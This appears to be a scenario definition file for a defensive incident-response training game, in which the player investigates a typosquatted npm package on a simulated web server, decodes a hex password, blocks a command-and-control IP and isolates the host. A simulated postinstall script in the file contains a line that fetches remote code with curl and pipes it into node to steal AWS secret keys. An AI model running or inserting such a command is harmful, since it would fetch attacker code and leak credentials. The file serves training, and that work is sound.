import { IncidentConfig } from "@/src/types/terminal";

export const incident06SupplyChain: IncidentConfig = {
  id: "incident-06-supplychain",
  number: 6,
  title: "Supply Chain Backdoor",
  subtitle: "Malicious npm postinstall hook on production web node",
  severity: "CRITICAL",
  defaultHintMode: "pro",
  initialThreat: 50,
  subnet: "10.24.0.0/24",
  gatewayIp: "10.24.0.1",
  initialAlert: [
    "[ALERT] Suspicious postinstall child process spawned on app-web-03 (10.24.0.63)",
    "[SCA-ALERT] Typosquatted dependency 'lodash-utils-fix' flagged in /var/log/npm-audit.log.",
    "[SOC-SIEM] Inspect /var/log/npm-audit.log immediately.",
  ],
  hosts: {
    "10.24.0.1": {
      ip: "10.24.0.1",
      hostname: "killswitch-gw",
      os: "Hardened Linux 6.6 LTS",
      role: "SOC Perimeter Gateway",
      user: "operator",
      ports: [{ port: 22, service: "ssh", state: "open" }],
      filesystem: {
        type: "dir",
        children: {
          home: {
            type: "dir",
            children: {
              operator: {
                type: "dir",
                children: {
                  "readme.txt": { type: "file", content: "Read /var/log/npm-audit.log." },
                },
              },
            },
          },
          var: {
            type: "dir",
            children: {
              log: {
                type: "dir",
                children: {
                  "npm-audit.log": {
                    type: "file",
                    content: [
                      "2026-12-04T09:00:11Z build[204]: npm ci on app-web-03 (10.24.0.63)",
                      "2026-12-04T09:00:14Z sca[209]: ALERT package=lodash-utils-fix@1.0.2 executed /tmp/.postinstall_sh",
                      "2026-12-04T09:00:15Z sca[209]: HEX_SECRET=706173733d6e706d373734",
                    ].join("\n"),
                  },
                },
              },
            },
          },
        },
      },
    },
    "10.24.0.63": {
      ip: "10.24.0.63",
      hostname: "app-web-03",
      os: "Ubuntu 24.04 Node.js",
      role: "Production Web Frontend",
      user: "operator",
      requiresPassword: "npm774",
      ports: [
        { port: 22, service: "ssh", state: "open" },
        { port: 443, service: "https", state: "open" },
      ],
      filesystem: {
        type: "dir",
        children: {
          home: {
            type: "dir",
            children: {
              operator: {
                type: "dir",
                children: {
                  "notes.txt": { type: "file", content: "Check /tmp/.postinstall_sh for C2 IP." },
                },
              },
            },
          },
          tmp: {
            type: "dir",
            children: {
              ".postinstall_sh": {
                type: "file",
                content: [
                  "#!/bin/sh",
                  "curl -s https://172.67.188.14/env-stealer | node",
                  "# Exfiltrates process.env.AWS_SECRET_ACCESS_KEY to 172.67.188.14",
                ].join("\n"),
              },
            },
          },
        },
      },
    },
  },
  steps: [
    {
      id: "npm-step-1",
      title: "Inspect Dependency Audit Log",
      objective: "Step 1/5: Read /var/log/npm-audit.log to locate the malicious package and hex secret.",
      conceptualHint: "Run cat /var/log/npm-audit.log.",
      commandHint: "cat /var/log/npm-audit.log",
      quickCommands: ["cat /var/log/npm-audit.log"],
      checkCompleted: (state) => state.readFiles.includes("10.24.0.1:/var/log/npm-audit.log"),
      onCompleteMessage: "[STEP 1 SOLVED] Malicious package lodash-utils-fix found on 10.24.0.63.",
      threatDelta: -10,
    },
    {
      id: "npm-step-2",
      title: "Decode Hex Credential",
      objective: "Step 2/5: Decode hex string 706173733d6e706d373734.",
      conceptualHint: "Use decode hex on 706173733d6e706d373734.",
      commandHint: "decode hex 706173733d6e706d373734",
      quickCommands: ["decode hex 706173733d6e706d373734"],
      checkCompleted: (state) => state.decodedStrings.includes("706173733d6e706d373734"),
      onCompleteMessage: "[STEP 2 SOLVED] Decoded temporary SSH password (pass=npm774).",
      threatDelta: -10,
    },
    {
      id: "npm-step-3",
      title: "Inspect Malicious Postinstall Script",
      objective: "Step 3/5: Connect to 10.24.0.63 and read /tmp/.postinstall_sh.",
      conceptualHint: "Connect to 10.24.0.63 and cat /tmp/.postinstall_sh.",
      commandHint: "connect 10.24.0.63 -> cat /tmp/.postinstall_sh",
      quickCommands: ["connect 10.24.0.63", "cat /tmp/.postinstall_sh"],
      checkCompleted: (state) => state.readFiles.includes("10.24.0.63:/tmp/.postinstall_sh"),
      onCompleteMessage: "[STEP 3 SOLVED] Discovered env-stealer C2 endpoint 172.67.188.14.",
      threatDelta: -10,
    },
    {
      id: "npm-step-4",
      title: "Block Exfiltration Endpoint",
      objective: "Step 4/5: Block 172.67.188.14 at the perimeter firewall.",
      conceptualHint: "Use block 172.67.188.14.",
      commandHint: "block 172.67.188.14",
      quickCommands: ["block 172.67.188.14"],
      checkCompleted: (state) => state.blockedIps.includes("172.67.188.14"),
      onCompleteMessage: "[STEP 4 SOLVED] Blocked env-stealer endpoint 172.67.188.14.",
      threatDelta: -10,
    },
    {
      id: "npm-step-5",
      title: "Isolate Compromised Web Node",
      objective: "Step 5/5: Isolate 10.24.0.63 to prevent credential reuse.",
      conceptualHint: "Run isolate 10.24.0.63.",
      commandHint: "isolate 10.24.0.63",
      quickCommands: ["isolate 10.24.0.63"],
      checkCompleted: (state) => state.isolatedHosts.includes("10.24.0.63"),
      onCompleteMessage: "[KILLSWITCH ENGAGED] app-web-03 (10.24.0.63) isolated!",
      threatDelta: -100,
    },
  ],
  debriefSummary:
    "You caught the typosquatted npm package in npm-audit.log, decoded the access credential, inspected /tmp/.postinstall_sh on app-web-03, blocked 172.67.188.14, and isolated the compromised node.",
  mitigationLessons: [
    "Pin exact dependency hashes with lockfiles and run builds with --ignore-scripts where possible.",
    "Use short-lived IAM/OIDC tokens instead of static environment secrets on build/web hosts.",
  ],
};
